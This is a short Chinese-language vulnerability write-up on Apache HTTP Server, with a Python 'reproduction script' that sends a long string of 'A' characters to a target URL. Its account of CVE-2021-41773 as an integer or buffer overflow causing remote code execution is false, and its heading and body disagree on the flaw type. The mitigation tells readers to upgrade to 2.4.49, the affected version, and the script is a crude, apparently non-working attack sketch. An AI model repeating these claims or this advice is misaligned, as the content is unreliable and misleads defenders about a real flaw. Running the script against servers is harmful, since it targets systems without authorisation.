# Apache HTTP Server 缓冲区溢出漏洞分析

本文分析 Apache HTTP Server 的整数溢出导致远程代码执行的漏洞。

## 漏洞描述

CVE-2021-41773 是一个整数溢出漏洞，影响 Apache HTTP Server < 2.4.49。
攻击者可通过构造恶意请求触发缓冲区溢出。

### 前置条件

- 目标运行 Apache HTTP Server < 2.4.49
- 未启用 mod_evasive 等防护

## 复现脚本

```python
import requests

def main():
    url = "http://target/"
    payload = "A" * 0x7fff
    r = requests.get(url + "/*" + payload)
    print(r.status_code)

main()
```

## 检测与缓解

检测：通过端口 80/443 的版本指纹判断。
缓解：升级 Apache HTTP Server 到 2.4.49 或更高版本。

## 相关工具

可用 `curl` 或 `burp` 工具辅助检测。
